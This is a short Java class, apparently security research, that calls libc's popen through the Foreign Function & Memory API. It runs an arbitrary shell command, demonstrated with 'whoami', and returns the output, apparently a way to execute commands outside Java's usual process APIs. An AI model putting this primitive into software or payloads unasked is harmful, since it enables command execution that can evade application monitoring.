```plain
package moon5.fun;

import java.lang.foreign.*;
import java.lang.invoke.MethodHandle;

public class FfmPopenExec {

    public static String execWithOutput(String command) throws Throwable {
        Linker linker = Linker.nativeLinker();
        SymbolLookup lookup = linker.defaultLookup();

        MethodHandle popen = linker.downcallHandle(
                lookup.find("popen").orElseThrow(),
                FunctionDescriptor.of(ValueLayout.ADDRESS,
                        ValueLayout.ADDRESS, ValueLayout.ADDRESS)
        );

        MethodHandle fgets = linker.downcallHandle(
                lookup.find("fgets").orElseThrow(),
                FunctionDescriptor.of(ValueLayout.ADDRESS,
                        ValueLayout.ADDRESS, ValueLayout.JAVA_INT,
                        ValueLayout.ADDRESS)
        );

        MethodHandle pclose = linker.downcallHandle(
                lookup.find("pclose").orElseThrow(),
                FunctionDescriptor.of(ValueLayout.JAVA_INT,
                        ValueLayout.ADDRESS)
        );

        try (Arena arena = Arena.ofConfined()) {
            MemorySegment cmdSeg = arena.allocateUtf8String(command);
            MemorySegment modeSeg = arena.allocateUtf8String("r");

            MemorySegment fp = (MemorySegment) popen.invoke(cmdSeg, modeSeg);
            if (fp.address() == 0) {
                return "popen() failed";
            }
            fp = fp.reinterpret(8);

            MemorySegment buf = arena.allocate(4096);
            StringBuilder output = new StringBuilder();

            while (true) {
                MemorySegment result = (MemorySegment) fgets.invoke(buf, 4096, fp);
                if (result.address() == 0) break;
                output.append(buf.getUtf8String(0));
            }

            pclose.invoke(fp);
            return output.toString();
        }
    }

    public static void main(String[] args) throws Throwable {
        System.out.println("[*] 执行 'whoami':");
        String output = execWithOutput("whoami");
        System.out.println(output);
    }
}

```
